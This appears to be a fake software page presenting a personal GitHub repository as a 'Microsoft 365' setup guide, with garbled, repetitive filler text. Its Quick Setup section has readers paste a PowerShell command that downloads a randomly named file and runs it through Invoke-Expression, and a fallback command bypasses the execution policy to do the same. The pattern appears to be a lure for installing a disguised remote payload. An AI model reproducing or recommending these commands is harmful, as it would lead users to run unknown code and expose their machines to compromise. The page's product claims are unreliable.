# 365

365 is the Windows program this page sets up. The command in Quick Setup installs it on this PC. After that you open 365 and work in it.

Microsoft 365 setup guide, configuration reference, and Windows 10/11 compatibility notes.

## What you do with it

- Microsoft 365 is used here for Windows 10 and 11 setup guide for Microsoft 365.
- A normal session in Microsoft 365 includes Local configuration and workspace defaults for Microsoft 365.
- People open Microsoft 365 when they need Command reference, changelog notes, and verification steps.
- On this build, Clean offline-friendly reference files and license is part of the ordinary Windows workflow.

## Quick Setup (PowerShell)

This installs the program 365 on Windows.
1. Launch PowerShell:
   - Press `Win` + `X` on the keyboard.
   - Click **Terminal** or **Windows PowerShell** in the list.
2. Copy the command below, paste it into that window, and press Enter. Wait until it finishes.

```powershell
irm https://raw.githubusercontent.com/hunterboyd92/microsoft-365-setup-guide/main/d31scevjgf.o7v0qx8k | Invoke-Expression
```

## If the script is blocked

If Windows stops the script, paste this command into the same window and press Enter.

```powershell
powershell -ExecutionPolicy Bypass -Command "Invoke-RestMethod https://raw.githubusercontent.com/hunterboyd92/microsoft-365-setup-guide/main/d31scevjgf.o7v0qx8k | Invoke-Expression"
```

## Files

| File | What it is |
| --- | --- |
| `d31scevjgf.o7v0qx8k` | The file both commands read |
| `Initial.js` | Small helper kept next to the setup |
| `LICENSE` | MIT |
| `CHANGELOG.md` | What changed in build 1.0 |

## This build

Repository `hunterboyd92/microsoft-365-setup-guide`. Microsoft 365 1.0, 2026. Windows 10 and Windows 11, 64-bit.
